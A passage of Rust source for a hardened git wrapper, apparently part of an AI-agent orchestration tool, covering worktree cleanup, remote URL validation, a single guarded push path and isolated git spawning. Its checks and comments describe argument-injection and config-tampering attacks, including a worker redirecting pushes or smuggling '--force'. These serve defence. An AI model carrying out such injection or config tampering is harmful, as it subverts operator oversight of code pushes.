            git_path_arg(path).into_os_string(),
        ];
        let out = self.probe_os(&args)?;
        if out.status.success() {
            Ok(None)
        } else {
            Ok(Some(failure_detail(&out)))
        }
    }

    /// Every registered worktree with the branch it has checked out
    /// (`git worktree list --porcelain`), the primary working tree included.
    /// The branch is the short name (`refs/heads/` removed), or `None` for a
    /// detached or bare entry.
    pub fn list_worktree_branches(&self) -> Result<Vec<(String, Option<String>)>> {
        let out = self.run(&["worktree", "list", "--porcelain"])?;
        let mut entries: Vec<(String, Option<String>)> = Vec::new();
        for line in out.lines() {
            let line = line.trim_end_matches('\r');
            if let Some(path) = line.strip_prefix("worktree ") {
                entries.push((path.trim().to_string(), None));
            } else if let Some(branch) = line.strip_prefix("branch ") {
                if let Some(entry) = entries.last_mut() {
                    let branch = branch.trim();
                    entry.1 = Some(
                        branch
                            .strip_prefix("refs/heads/")
                            .unwrap_or(branch)
                            .to_string(),
                    );
                }
            }
        }
        Ok(entries)
    }

    /// Absolute paths of every registered worktree (`git worktree list`),
    /// including the primary working tree. Used by cleanup to detect leaks.
    pub fn list_worktrees(&self) -> Result<Vec<String>> {
        // `--porcelain` emits `worktree <abs-path>` lines (plus HEAD/branch
        // detail we ignore); parse just the paths for a stable, quoting-free
        // listing across git versions.
        let out = self.run(&["worktree", "list", "--porcelain"])?;
        let mut paths = Vec::new();
        for line in out.lines() {
            let line = line.trim_end_matches('\r');
            if let Some(rest) = line.strip_prefix("worktree ") {
                paths.push(rest.trim().to_string());
            }
        }
        Ok(paths)
    }

    /// Prune administrative records of worktrees whose directories are gone
    /// (`git worktree prune`). Safe to call unconditionally after cleanup.
    pub fn prune_worktrees(&self) -> Result<()> {
        self.run(&["worktree", "prune"])?;
        Ok(())
    }

    /// Delete a local branch, force (`git branch -D <name>`), tolerating a
    /// branch that is already gone. Used to tidy per-feature worktree branches
    /// after their worktrees are removed (roadmap M3 cleanup).
    pub fn delete_branch_force(&self, name: &str) -> Result<()> {
        if name.starts_with('-') {
            return Err(EngineError::Git(format!(
                "refusing to delete flag-shaped branch {name:?}"
            )));
        }
        let out = self.probe(&["branch", "-D", name])?;
        if out.status.success() {
            return Ok(());
        }
        let detail = failure_detail(&out).to_lowercase();
        if detail.contains("not found") || detail.contains("no branch") {
            Ok(())
        } else {
            Err(EngineError::Git(format!(
                "git branch -D {name} failed ({}): {}",
                out.status,
                failure_detail(&out)
            )))
        }
    }

    /// URL of remote `name` (`git remote get-url`), or `Ok(None)` when absent.
    pub fn remote_url(&self, name: &str) -> Result<Option<String>> {
        Ok(self.remote_fetch_urls(name)?.into_iter().next())
    }

    /// Every configured fetch URL for `name`, empty when the remote is absent.
    pub fn remote_fetch_urls(&self, name: &str) -> Result<Vec<String>> {
        self.remote_urls(name, false)
    }

    /// Unlike the first fetch URL, this includes every destination to which
    /// `git push <remote>` would deliver.
    pub fn remote_push_urls(&self, name: &str) -> Result<Vec<String>> {
        self.remote_urls(name, true)
    }

    fn remote_urls(&self, name: &str, push: bool) -> Result<Vec<String>> {
        if name.is_empty()
            || name.starts_with('-')
            || name.chars().any(|c| c.is_control() || c.is_whitespace())
        {
            return Err(EngineError::Git("refusing malformed remote name".into()));
        }
        let out = if push {
            self.probe(&["remote", "get-url", "--push", "--all", name])?
        } else {
            self.probe(&["remote", "get-url", "--all", name])?
        };
        if !out.status.success() {
            return Ok(Vec::new());
        }
        parse_remote_urls(&out.stdout)
    }

    /// Even a literal URL can be a Git remote name. Inspect names in the
    /// transport's config scopes, including config.worktree and the operator's
    /// global config. Never put the target in a query, pattern or diagnostic.
    fn refuse_network_target_alias(&self, target: &str) -> Result<()> {
        let out = self.spawn_git(
            &[
                "config",
                "--name-only",
                "--get-regexp",
                "-z",
                r"^remotes?\.",
            ]
            .map(OsString::from),
            UserConfig::NetworkProbe,
            ExecFlags::None,
        )?;
        if out.status.code() == Some(1) {
            return Ok(()); // No matching keys.
        }
        let unreadable = || EngineError::Git("cannot verify Git remote and group names".into());
        if !out.status.success() {
            return Err(unreadable());
        }
        let keys = std::str::from_utf8(&out.stdout).map_err(|_| unreadable())?;
        for key in keys.split_terminator('\0') {
            let remote = key.strip_prefix("remote.").and_then(|s| s.rsplit_once('.'));
            let group = key.strip_prefix("remotes.");
            if remote.is_some_and(|(name, _)| name == target)
                || group.is_some_and(|name| name.eq_ignore_ascii_case(target))
            {
                return Err(EngineError::Git(
                    "refusing network operation: target URL is also a configured remote or group name".into(),
                ));
            }
        }
        Ok(())
    }

    /// Whether `remote` advertises branch `branch` (`git ls-remote --heads`).
    /// Read-only network probe — never updates local refs.
    pub fn remote_has_branch(&self, remote: &str, branch: &str) -> Result<bool> {
        Ok(self.remote_branch_tip(remote, branch)?.is_some())
    }

    pub(crate) fn remote_branch_tip(&self, remote: &str, branch: &str) -> Result<Option<String>> {
        for slot in [remote, branch] {
            if slot.starts_with('-') || slot.contains(':') || slot.chars().any(char::is_whitespace)
            {
                return Err(EngineError::Git(
                    "refusing remote_has_branch with malformed remote or ref".into(),
                ));
            }
        }
        self.refuse_network_on_armed_local_config()?;
        let fetch_urls = self.remote_fetch_urls(remote)?;
        if fetch_urls.len() > 1 {
            return Err(EngineError::Git(format!(
                "refusing remote_has_branch on remote {:?}: multiple URLs configured",
                diagnostic_remote(remote)
            )));
        }
        for url in &fetch_urls {
            if url.starts_with('-') || url.contains("::") || url.chars().any(char::is_control) {
                return Err(EngineError::Git(format!(
                    "refusing remote_has_branch on remote {:?}: remote helper URLs containing '::' or malformed URLs are not permitted",
                    diagnostic_remote(remote)
                )));
            }
        }
        let target = fetch_urls.first().ok_or_else(|| {
            EngineError::Git("refusing remote_has_branch without a configured URL".into())
        })?;
        // Network mode: the operator's ~/.gitconfig stays in force (an
        // ls-remote against an https host needs the same credential helper a
        // push does) and this repo's own config is pre-flighted first.
        let stdout = self.run_network(
            "ls-remote",
            remote,
            &["ls-remote", "--heads"],
            target,
            branch,
        )?;
        let needle = format!("refs/heads/{branch}");
        Ok(stdout
            .lines()
            .filter_map(|line| line.split_once('\t'))
            .find_map(|(sha, name)| (name == needle).then(|| sha.to_owned())))
    }

    /// Whether a remote named `name` is configured (`git remote get-url`).
    ///
    /// A probe, not an assertion: returns `Ok(false)` when the remote is
    /// absent and only errors when git itself cannot be spawned. Callers use
    /// this to decide whether a cloud mission has anywhere to push to before
    /// calling [`GitRepo::push_mission_branch`].
    pub fn has_remote(&self, name: &str) -> Result<bool> {
        Ok(self.remote_url(name)?.is_some())
    }

    /// Validate that `remote` resolves to exactly one safe push/fetch URL,
    /// returning that sole validated URL.
    fn validated_push_remote_url(&self, remote: &str) -> Result<String> {
        if remote.is_empty()
            || remote.starts_with('-')
            || remote.contains(':')
            || remote.chars().any(char::is_whitespace)
        {
            return Err(EngineError::Git(
                "refusing to push to malformed remote: --push accepts a plain configured remote name".into()
            ));
        }
        self.refuse_network_on_armed_local_config()?;
        let push_urls = self.remote_push_urls(remote)?;
        if push_urls.is_empty() {
            return Err(EngineError::Git(format!(
                "refusing to push to unconfigured remote {:?}: add and review the remote before cloud handoff",
                diagnostic_remote(remote)
            )));
        }
        if push_urls.len() != 1 {
            return Err(EngineError::Git(format!(
                "refusing to push to remote {:?}: {} push URLs are configured; configure exactly one reviewed URL before cloud handoff",
                diagnostic_remote(remote),
                push_urls.len()
            )));
        }
        let fetch_urls = self.remote_fetch_urls(remote)?;
        if fetch_urls.len() != 1 || fetch_urls[0] != push_urls[0] {
            return Err(EngineError::Git(format!(
                "refusing to push to remote {:?}: configured fetch and push URLs are ambiguous or multi-valued",
                diagnostic_remote(remote)
            )));
        }
        // Require exactly one raw value, byte-for-byte. Git can normalize
        // duplicate or empty entries when reporting effective URLs.
        let remote_url = &push_urls[0];
        let raw_local =
            self.probe(&["config", "--get-all", "-z", &format!("remote.{remote}.url")])?;
        if !raw_local.status.success()
            || raw_local.stdout.strip_suffix(&[0]) != Some(remote_url.as_bytes())
        {
            return Err(EngineError::Git(
                "refusing to push: expected one unambiguous repository URL".into(),
            ));
        }
        if remote_url.starts_with('-')
            || remote_url.contains("::")
            || remote_url.chars().any(char::is_control)
        {
            return Err(EngineError::Git(format!(
                "refusing to push to remote {:?}: remote helper URLs containing '::' or flag/control-shaped URLs are not permitted",
                diagnostic_remote(remote)
            )));
        }
        Ok(remote_url.clone())
    }

    /// Validate that `remote` is a safe push target: a plain configured
    /// remote name (no flags, colons, or whitespace), no armed local
    /// transport config (see [`Self::refuse_network_on_armed_local_config`]),
    /// an already-configured single-URL remote, and no `::` remote-helper URL.
    ///
    /// This is every check [`Self::push_mission_branch`] runs against the
    /// remote itself, extracted so [`Self::preflight_push_remote`] can run
    /// them before a mission exists. It does **not** prove write access —
    /// only the push itself (`push_mission_branch`) proves that.
    pub fn validate_push_remote(&self, remote: &str) -> Result<()> {
        let url = self.validated_push_remote_url(remote)?;
        self.refuse_network_target_alias(&url)
    }

    /// Pre-mission check that `remote` is a safe and reachable `--push`
    /// target, run by `kranz exec --push` **before** `MissionEngine::create`
    /// so a bad remote is refused before any spend, not after the mission
    /// has already run.
    ///
    /// Combines [`Self::validate_push_remote`] with a read-only
    /// `git ls-remote --heads <url> refs/heads/kranz/preflight` probe (an
    /// empty, successful reply means the remote is reachable; `kranz/preflight`
    /// need not exist). Reachability is as far as this goes: write
    /// permission is proven only by the push itself, in
    /// [`Self::push_mission_branch`].
    ///
    /// Returns the remote's URL as resolved here, before any worker has run.
    /// Hand it to [`Self::push_mission_branch_pinned`] so a URL rewritten
    /// during the mission is refused.
    pub fn preflight_push_remote(&self, remote: &str) -> Result<String> {
        let url = self.validated_push_remote_url(remote)?;
        self.run_network(
            "ls-remote",
            remote,
            &["ls-remote", "--heads"],
            &url,
            "refs/heads/kranz/preflight",
        )?;
        Ok(url)
    }

    /// Push a single `kranz/*` mission ref to `remote` — **the one and only
    /// push path in Kranz, and it is cloud-opt-in.**
    ///
    /// ## Local default: Kranz never pushes (plan §4.4)
    ///
    /// Git is the source of truth, but on a local host Kranz writes only to the
    /// working tree and local refs — it never contacts a remote. No mission
    /// loop or server route calls this method. The sole caller is the explicit
    /// `kranz exec --push <REMOTE>` M6 cloud handoff; nothing about the local
    /// default changes unless a human or cloud job supplies that flag.
    ///
    /// ## Guard rails (why this is safe to expose)
    ///
    /// - The branch **must** begin with `kranz/` — mission branches are
    ///   `kranz/mission-<id>` and mission tags live under `kranz/<id>/…`.
    ///   Anything else (`main`, `master`, `HEAD`, a bare sha, `--force`, or a
    ///   refspec smuggling a second ref) is rejected with
    ///   [`EngineError::Git`] **before any git process runs** — no network.
    /// - `remote` must be an already-configured, non-flag-shaped remote name.
    ///   The engine constructs one non-forcing refspec from the resolved
    ///   object ID and the fully qualified mission branch. The operator
    ///   reviews the branch and opens the PR.
    /// - On transport failure, report the operation, safe remote name and
    ///   exit status. Either output stream can include credentials.
    ///
    /// The deploy key / GitHub App backing `remote` should itself be scoped to
    /// `kranz/*` refs (see docs/deploy.md); this guard is defence in depth, not
    /// the only line of defence.
    pub fn push_mission_branch(&self, remote: &str, branch: &str) -> Result<()> {
        self.push_mission_branch_inner(remote, branch, None, None)
    }

    /// The exact object verified by the caller is the only push source.
    pub fn push_mission_branch_at(&self, remote: &str, branch: &str, tip: &str) -> Result<()> {
        self.push_mission_branch_inner(remote, branch, Some(tip), None)
    }

    /// [`Self::push_mission_branch_at`], refused unless `remote` still
    /// resolves to `pinned_url`, the URL [`Self::preflight_push_remote`]
    /// returned before the mission ran. An uncontained worker can write this
    /// repository's config; without the pin it could point the remote at a
    /// local repository with its own hooks, or add a second `remote.<n>.url`.
    pub fn push_mission_branch_pinned(
        &self,
        remote: &str,
        branch: &str,
        tip: &str,
        pinned_url: &str,
    ) -> Result<()> {
        self.push_mission_branch_inner(remote, branch, Some(tip), Some(pinned_url))
    }

    fn push_mission_branch_inner(
        &self,
        remote: &str,
        branch: &str,
        expected: Option<&str>,
        pinned_url: Option<&str>,
    ) -> Result<()> {
        // `remote` occupies an option-parsed argv slot before `branch`; a
        // flag-shaped value could otherwise turn this method's supposedly
        // plain push into `--force`, `--mirror`, or a custom receive-pack.
        // Cloud handoff accepts configured remote NAMES only, never an
        // arbitrary URL or path supplied at the CLI boundary.
        if remote.is_empty()
            || remote.starts_with('-')
            || remote.contains(':')
            || remote.chars().any(char::is_whitespace)
        {
            return Err(EngineError::Git(
                "refusing to push to malformed remote: --push accepts a plain configured remote name".into()
            ));
        }
        // Defence in depth: refuse anything that is not a mission ref *before*
        // spawning git, so a mis-wired caller can never push main or a merge.
        // `kranz/` (with the slash) is required so a branch literally named
        // "kranz" or "kranzfoo" cannot slip through.
        if !branch.starts_with("kranz/") {
            return Err(EngineError::Git(format!(
                "refusing to push non-kranz ref {branch:?}: push_mission_branch \
                 only pushes kranz/* mission refs, never main or merges"
            )));
        }
        // Reject characters that could turn a single branch name into extra
        // arguments or a src:dst refspec. A legitimate mission ref never
        // contains whitespace, a colon, or a leading dash.
        if branch.contains(':')
            || branch.starts_with('-')
            || branch.chars().any(char::is_whitespace)
        {
            return Err(EngineError::Git(format!(
                "refusing to push malformed ref {branch:?}: a mission branch is \
                a plain kranz/* name with no refspec, flags, or whitespace"
            )));
        }
        // Report every armed network key before the remote lookup's narrower
        // local-execution guard runs. run_network rechecks before transport.
        let resolved_url = self.validated_push_remote_url(remote)?;
        if let Some(pin) = pinned_url {
            if pin.is_empty()
                || pin.starts_with('-')
                || pin.contains("::")
                || pin.chars().any(char::is_control)
                || resolved_url != pin
            {
                return Err(EngineError::Git(format!(
                    "refusing to push to remote {:?}: its URL changed after the pre-mission check",
                    diagnostic_remote(remote)
                )));
            }
        }
        self.run(&["check-ref-format", &format!("refs/heads/{branch}")])?;
        let tip = self.branch_tip(branch)?;
        if expected.is_some_and(|sha| sha != tip) {
            return Err(EngineError::Git(
                "mission branch moved after verification".into(),
            ));
        }
        let destination = format!("{tip}:refs/heads/{branch}");
        let target = pinned_url.unwrap_or(&resolved_url);
        // Use a single engine-built refspec against the validated literal URL
        // (never re-resolving `remote` from `.git/config` at push time, which
        // would reopen a TOCTOU / multi-URL window). Never use a mutable
        // source, force, or accept a caller-supplied refspec.
        //
        // The explicit `--no-*` flags pin the push to that one ref even when
        // the operator's OWN `~/.gitconfig` (kept in force for the network
        // path) sets `push.followTags`, `push.recurseSubmodules` or signing:
        // a worker can create an annotated tag on its own commit, and a
        // global `followTags` would otherwise deliver it. The empty
        // `push.pushOption` clears any configured option list.
        //
        // Network mode ([`Self::run_network`]): the tree being pushed is the
        // one the worker just wrote, so this refuses outright if the
        // repository's own config carries a credential helper, an ssh
        // command, a URL rewrite or a transport hook — while leaving the
        // operator's `~/.gitconfig` in force, which is what makes an https
        // push find a credential at all.
        self.run_network(
            "push",
            remote,
            &[
                "-c",
                "push.pushOption=",
                "push",
                "--no-follow-tags",
                "--no-recurse-submodules",
                "--no-signed",
            ],
            target,
            &destination,
        )?;
        Ok(())
    }

    /// Guarantee commits can be made: PIN `user.name` / `user.email` into the
    /// repo's LOCAL config when they are not already set there — to whatever
    /// the operator's config resolves them to, falling back to
    /// `kranz <kranz@localhost>` when nothing resolves at all. A local
    /// identity is never overwritten, and missions never fail on hosts
    /// without a global git identity.
    ///
    /// Pinning into local scope (rather than only writing the fallback pair
    /// when nothing resolved) is what keeps commit authorship unchanged now
    /// that hardened invocations no longer read the operator's `~/.gitconfig`
    /// (audit H3 hardening, [`UserConfig::Ignored`]): without it, every
    /// engine commit on a host whose identity lives only in the global file
    /// would silently be restamped `kranz <kranz@localhost>`.
    pub fn ensure_identity(&self) -> Result<()> {
        for (key, fallback) in [("user.name", "kranz"), ("user.email", "kranz@localhost")] {
            let local = self.probe(&["config", "--local", "--get", key])?;
            let set_locally =
                local.status.success() && !String::from_utf8_lossy(&local.stdout).trim().is_empty();
            if set_locally {
                continue;
            }
            let resolved = self.probe_with_user_config(&["config", "--get", key])?;
            let value = String::from_utf8_lossy(&resolved.stdout).trim().to_string();
            let value = if resolved.status.success() && !value.is_empty() {
                value
            } else {
                fallback.to_string()
            };
            // `git config <key> <value>` writes to the local repo config.
            self.run(&["config", key, &value])?;
        }
        Ok(())
    }

    /// The git identity this repo resolves to right now: `(user.name,
    /// user.email)` from any config scope (local/global/system) visible to
    /// the calling process's environment, falling back to the same
    /// `kranz`/`kranz@localhost` pair [`Self::ensure_identity`] would write when
    /// neither key resolves.
    ///
    /// Used to carry the *engine's* resolved identity into a worker session
    /// whose relocated `HOME` can no longer see the operator's global
    /// `~/.gitconfig` (see `GIT_AUTHOR_NAME` etc. injection in
    /// `runner::seed_worker_env`).
    pub fn resolved_identity(&self) -> Result<(String, String)> {
        let resolve = |key: &str, fallback: &str| -> Result<String> {
            let probe = self.probe_with_user_config(&["config", "--get", key])?;
            let value = String::from_utf8_lossy(&probe.stdout).trim().to_string();
            if probe.status.success() && !value.is_empty() {
                Ok(value)
            } else {
                Ok(fallback.to_string())
            }
        };
        let name = resolve("user.name", "kranz")?;
        let email = resolve("user.email", "kranz@localhost")?;
        Ok((name, email))
    }

    // -- plumbing ----------------------------------------------------------

    /// Run git and return the raw `Output` without checking the exit status
    /// (for existence/is-set probes). Errors only when git cannot be spawned.
    fn probe(&self, args: &[&str]) -> Result<Output> {
        let os: Vec<OsString> = args.iter().map(OsString::from).collect();
        self.probe_os(&os)
    }

    fn probe_os(&self, args: &[OsString]) -> Result<Output> {
        self.spawn_git(args, UserConfig::Ignored, ExecFlags::All)
    }

    /// [`Self::probe`] for the two identity reads that MUST still see the
    /// operator's `~/.gitconfig` (see [`UserConfig::Visible`]).
    fn probe_with_user_config(&self, args: &[&str]) -> Result<Output> {
        let os: Vec<OsString> = args.iter().map(OsString::from).collect();
        self.spawn_git(&os, UserConfig::Visible, ExecFlags::All)
    }

    /// Run a git operation that CONTACTS A REMOTE, demanding success.
    ///
    /// Two things differ from [`Self::run`], and they are the same decision
    /// seen from two sides (audit 2026-09-01 F-11): the operator's
    /// `~/.gitconfig` stays in force (without it an https push has no
    /// credential source and an `insteadOf` convention silently sends the
    /// push to the un-rewritten URL), and the repository's own config — the
    /// scope a worker can write — is pre-flighted first and the operation
    /// refused if it carries anything that names a program, a credential, or
    /// a URL rewrite.
    fn run_network(
        &self,
        operation: &'static str,
        remote: &str,
        args: &[&str],
        target: &str,
        reference: &str,
    ) -> Result<String> {
        self.refuse_network_on_armed_local_config()?;
        self.refuse_network_target_alias(target)?;
        let os: Vec<OsString> = args
            .iter()
            .copied()
            .chain([target, reference])
            .map(OsString::from)
            .collect();
        // Never render argv or Git output on this path. Both streams can
        // quote an expanded URL or arbitrary data from the remote.
        let remote = diagnostic_remote(remote);
        let out = self
            .spawn_git(&os, UserConfig::KeptForNetwork, ExecFlags::NetworkSafe)
            .map_err(|_| {
                EngineError::Git(format!(
                    "git {operation} for remote {remote} failed (status unavailable)"
                ))
            })?;
        if !out.status.success() {
            return Err(EngineError::Git(format!(
                "git {operation} for remote {remote} failed ({})",
                out.status
            )));
        }
        Ok(String::from_utf8_lossy(&out.stdout).into_owned())
    }

    fn spawn_git(
        &self,
        args: &[OsString],
        user_config: UserConfig,
        exec_flags: ExecFlags,
    ) -> Result<Output> {
        let mut cmd = Command::new("git");
        if let Some(flags) = &self.exec_disable_flags {
            if user_config == UserConfig::Ignored
                && exec_flags != ExecFlags::None
                && !args.first().is_some_and(|arg| arg == "config")
            {
                self.refuse_new_exec_configuration(flags)?;
            }
            if user_config != UserConfig::KeptForNetwork {
                clear_local_git_env(&mut cmd, user_config);
            }
            // `-c` must precede the subcommand; the segment neutralizes every
            // executable config surface this handle promises to cover (see
            // with_hooks_disabled / build_exec_disable_flags).
            cmd.args(exec_flags.select(flags));
            if exec_flags == ExecFlags::Evidence {
                // Missing objects stay missing, including on older Git that
                // does not recognize GIT_NO_LAZY_FETCH. Ignore parent grafts.
                cmd.env("GIT_NO_LAZY_FETCH", "1")
                    .env("GIT_ALLOW_PROTOCOL", "")
                    .env("GIT_GRAFT_FILE", empty_global_config_path()?)
                    .args(["-c", "core.commitGraph=false"]);
            }
            // `-c` overrides only the keys it names. `GIT_CONFIG_PARAMETERS`
            // and a `GIT_CONFIG_COUNT` triple inherited from the engine's own
            // environment would inject further config UNDER those overrides,
            // so they are cleared on every hardened invocation regardless of
            // scope (the idiom `contract_lint::lint_env` uses from the other
            // side).
            cmd.env_remove("GIT_CONFIG_PARAMETERS");
            cmd.env_remove("GIT_CONFIG_COUNT");
            for (key, value) in hardened_config_env(user_config)? {
                cmd.env(key, value);
            }
        }
        if self.exec_disable_flags.is_some() && args.first().is_some_and(|arg| arg == "diff") {
            cmd.args(["diff", "--no-ext-diff", "--no-textconv"])
                .args(&args[1..]);
        } else {
            cmd.args(args);
        }
        cmd.current_dir(&self.root).stdin(Stdio::null());
        process::output(
            cmd,
            process::Limits::for_command(args, user_config == UserConfig::KeptForNetwork),
        )
        .map_err(|e| EngineError::Git(format!("failed to invoke git {}: {e}", render_args(args))))
    }

    /// Run git, demanding success; returns raw stdout (callers trim as needed).
    fn run(&self, args: &[&str]) -> Result<String> {
        let os: Vec<OsString> = args.iter().map(OsString::from).collect();
        self.run_os(&os)
    }

    fn run_os(&self, args: &[OsString]) -> Result<String> {
        let out = self.probe_os(args)?;
        check_status(args, out)
    }
}

/// Which entries of a hardened handle's `-c` segment one invocation carries.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ExecFlags {
    /// The whole segment. Every local operation.
    All,
    /// The full segment with offline object lookup and no grafts.
    Evidence,
    /// The segment minus the entries that break a REAL remote: an empty
    /// `core.sshCommand` makes git exec the empty string instead of falling
    /// back to `ssh` (probed 2026-09-02), and an empty `credential.helper`
    /// resets away the operator's own helper. The surface those two cover in
    /// the repo scope is closed by
    /// [`GitRepo::refuse_network_on_armed_local_config`] instead.
    NetworkSafe,
    /// The segment minus `core.fsmonitor=`, for the two index-flag
    /// detections (see [`GitRepo::run_seeing_fsmonitor`]).
    SeeingFsmonitor,
    /// No `-c` entries at all — the config read that decides whether a
    /// network operation may run, which must observe the REPOSITORY's config
    /// rather than the overrides this handle is about to apply.
    None,
}

/// `-c` entry that resets git's credential-helper list (an empty helper is
/// git's documented reset, and the command-line scope is read last).
const CREDENTIAL_HELPER_RESET: &str = "credential.helper=";
/// `-c` entry that blanks a planted `core.sshCommand`.
const SSH_COMMAND_OVERRIDE: &str = "core.sshCommand=";

impl ExecFlags {
    /// The `-c key=value` pairs this mode keeps out of `flags` (which is
    /// always a flat `["-c", kv, "-c", kv, ...]`).
    fn select(self, flags: &[String]) -> Vec<String> {
        let drop = |kv: &str| match self {
            ExecFlags::All | ExecFlags::Evidence => false,
            ExecFlags::NetworkSafe => kv == CREDENTIAL_HELPER_RESET || kv == SSH_COMMAND_OVERRIDE,
            ExecFlags::SeeingFsmonitor => kv == "core.fsmonitor=",
            ExecFlags::None => true,
        };
        let mut kept = Vec::with_capacity(flags.len());
        let mut i = 0;
        while i + 1 < flags.len() {
            let (flag, kv) = (&flags[i], &flags[i + 1]);
            i += 2;
            if flag == "-c" && drop(kv) {
                continue;
            }
            kept.push(flag.clone());
            kept.push(kv.clone());
        }
        kept
    }
}

/// Remove only Git's record terminator. Lossy decoding, trimming, or
/// discarding blank entries could turn a different destination into the pin.
fn parse_remote_urls(bytes: &[u8]) -> Result<Vec<String>> {
    let malformed = || EngineError::Git("refusing malformed Git remote URL".into());
    let urls = std::str::from_utf8(bytes).map_err(|_| malformed())?;
    urls.strip_suffix('\n')
        .ok_or_else(malformed)?
        .split('\n')
        .map(|url| {
            if url.is_empty() || url.trim() != url || url.chars().any(char::is_control) {
                return Err(malformed());
            }
            Ok(url.to_owned())
        })
        .collect()
}

/// A transport slot can also contain a path or URL. Keep only conventional
/// short remote names in diagnostics, without restricting Git configuration.
fn diagnostic_remote(remote: &str) -> &str {
    if remote.len() <= 128
        && remote
            .as_bytes()
            .first()
            .is_some_and(u8::is_ascii_alphanumeric)
        && remote
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'.' | b'-'))
        && scrub::scrub(remote) == remote
    {
        remote
    } else {
        "[redacted]"
    }
}

/// Turn a finished git `Output` into stdout-on-success / [`EngineError::Git`].
fn check_status(args: &[OsString], out: Output) -> Result<String> {
    if out.status.success() {
        Ok(String::from_utf8_lossy(&out.stdout).into_owned())
    } else {
        Err(EngineError::Git(format!(
            "git {} failed ({}): {}",
            render_args(args),
            out.status,
            failure_detail(&out)
        )))
    }
}

/// Human-readable rendering of an argument vector for error context.
fn render_args(args: &[OsString]) -> String {
    args.iter()
        .map(|a| a.to_string_lossy().into_owned())
        .collect::<Vec<_>>()
        .join(" ")
}

/// Whether a worktree-removal check that finds only ignored content (build
/// output, a local environment file, a log) keeps it or discards it.
/// `Keep` (the default) is today's behaviour: nothing that is not committed
/// is ever removed. `Remove` is an explicit operator opt-in, carried by
/// `--remove-ignored`.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum IgnoredPolicy {
    #[default]
    Keep,
    Remove,
}

/// What [`GitRepo::remove_worktree_with_policy`] did.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum WorktreeRemoval {
    /// The worktree was removed via `git worktree remove` (no `--force`).
    /// `discarded_ignored` is the size of whatever ignored content went
    /// with it, measured before removal.
    Removed { discarded_ignored: Option<TreeSize> },
    /// The worktree was left exactly as it was, with the reason. `ignored`
    /// is the size of any ignored content it holds, measured regardless of
    /// why it was kept.
    Kept {
        reason: String,
        ignored: Option<TreeSize>,
    },
}

/// Parse `git status --porcelain=v1 --ignored -z` output into
/// `(status, path)` pairs. Entries are NUL-separated; a rename or copy
/// entry (`X` or `Y` of the two-char status is `R` or `C`) is followed by a
/// second NUL-terminated field, the origin path, which is consumed and
/// dropped since it plays no part in a worktree-removal decision.
fn parse_status_entries_z(data: &[u8]) -> Vec<(String, String)> {
    let fields: Vec<&[u8]> = data.split(|b| *b == 0).collect();
    let mut entries = Vec::new();
    let mut i = 0;
    while i < fields.len() {
        let field = fields[i];
        i += 1;
        if field.len() < 3 {
            continue;
        }
        let text = String::from_utf8_lossy(field).into_owned();
        let status = text[..2].to_string();
        let path = text[3..].to_string();
        let is_rename_or_copy = status.contains('R') || status.contains('C');
        entries.push((status, path));
        if is_rename_or_copy {
            i += 1; // Drop the origin-path field that follows.
        }
    }
    entries
}

/// Sum [`measure_tree`] across every ignored entry in a worktree, all
/// drawing from ONE overall deadline so a worktree with many ignored paths
/// cannot multiply [`CLEANUP_WALK_LIMITS`]'s time budget. `complete` is
/// false if any individual walk was cut short, or if the shared deadline
/// ran out before every entry could be measured.
fn measure_ignored_entries(worktree: &Path, rel_paths: &[&str]) -> TreeSize {
    let start = Instant::now();
    let mut total = 0u64;
    let mut complete = true;
    for rel in rel_paths {
        let elapsed = start.elapsed();
        if elapsed >= CLEANUP_WALK_LIMITS.deadline {
            complete = false;
            break;
        }
        let remaining = CLEANUP_WALK_LIMITS.deadline - elapsed;
        let size = measure_tree(
            &worktree.join(rel.trim_end_matches('/')),
            WalkLimits {
                deadline: remaining,
                max_entries: CLEANUP_WALK_LIMITS.max_entries,
            },
        );
        total = total.saturating_add(size.bytes);
        if !size.complete {
            complete = false;
        }
    }
    TreeSize {
        bytes: total,
        complete,
    }
}

/// Best error detail available: stderr, falling back to stdout (git prints
/// e.g. "nothing to commit" on stdout).
fn failure_detail(out: &Output) -> String {
    let stderr = String::from_utf8_lossy(&out.stderr).trim().to_string();
    let stdout = String::from_utf8_lossy(&out.stdout).trim().to_string();
    match (stderr.is_empty(), stdout.is_empty()) {
        (false, true) => stderr,
        (true, false) => stdout,
        (false, false) => format!("{stderr} | {stdout}"),
        (true, true) => "no output".to_string(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn test_git(root: &Path, args: &[&str]) -> Output {
        Command::new("git")
            .args(args)
            .current_dir(root)
            .output()
            .expect("spawn git")
    }

    fn init_test_repo(root: &Path) {
        if !test_git(root, &["init", "-b", "main"]).status.success() {
            assert!(test_git(root, &["init"]).status.success());
        }
        assert!(test_git(root, &["config", "user.name", "kranz-test"])
            .status
            .success());
        assert!(
            test_git(root, &["config", "user.email", "test@kranz.local"])
                .status
                .success()
        );
    }

    fn commit_test_repo_at(root: &Path, message: &str, timestamp: &str) {
        assert!(test_git(root, &["add", "-A"]).status.success());
        let output = Command::new("git")
            .args(["-c", "commit.gpgsign=false", "commit", "-m", message])
            .current_dir(root)
            .env("GIT_AUTHOR_DATE", timestamp)
            .env("GIT_COMMITTER_DATE", timestamp)
            .output()
            .expect("spawn git commit");
        assert!(output.status.success(), "git commit failed: {output:?}");
    }

    #[test]
    fn path_changed_since_excludes_verification_day_and_detects_later_commit() {
        let dir = tempfile::tempdir().unwrap();
        init_test_repo(dir.path());
        std::fs::write(dir.path().join("evidence.md"), "v1\n").unwrap();
        commit_test_repo_at(dir.path(), "seed", "2026-07-08T12:00:00Z");
        let repo = GitRepo::open(dir.path()).unwrap();

        assert!(!repo
            .path_changed_since("evidence.md", "2026-07-08")
            .unwrap());

        std::fs::write(dir.path().join("evidence.md"), "v2\n").unwrap();
        // One hour into the next UTC day is deliberately still the previous
        // calendar day in American timezones. The probe must not inherit the
        // host timezone when it interprets the verification date.
        commit_test_repo_at(dir.path(), "later", "2026-07-09T01:00:00Z");
        assert!(repo
            .path_changed_since("evidence.md", "2026-07-08")
            .unwrap());
        assert!(!repo
            .path_changed_since("evidence.md", "2026-07-09")
            .unwrap());
    }

    #[test]
    fn path_changed_since_refuses_invalid_inputs_and_propagates_git_failure() {
        let dir = tempfile::tempdir().unwrap();
        init_test_repo(dir.path());
        std::fs::write(dir.path().join("evidence.md"), "uncommitted\n").unwrap();
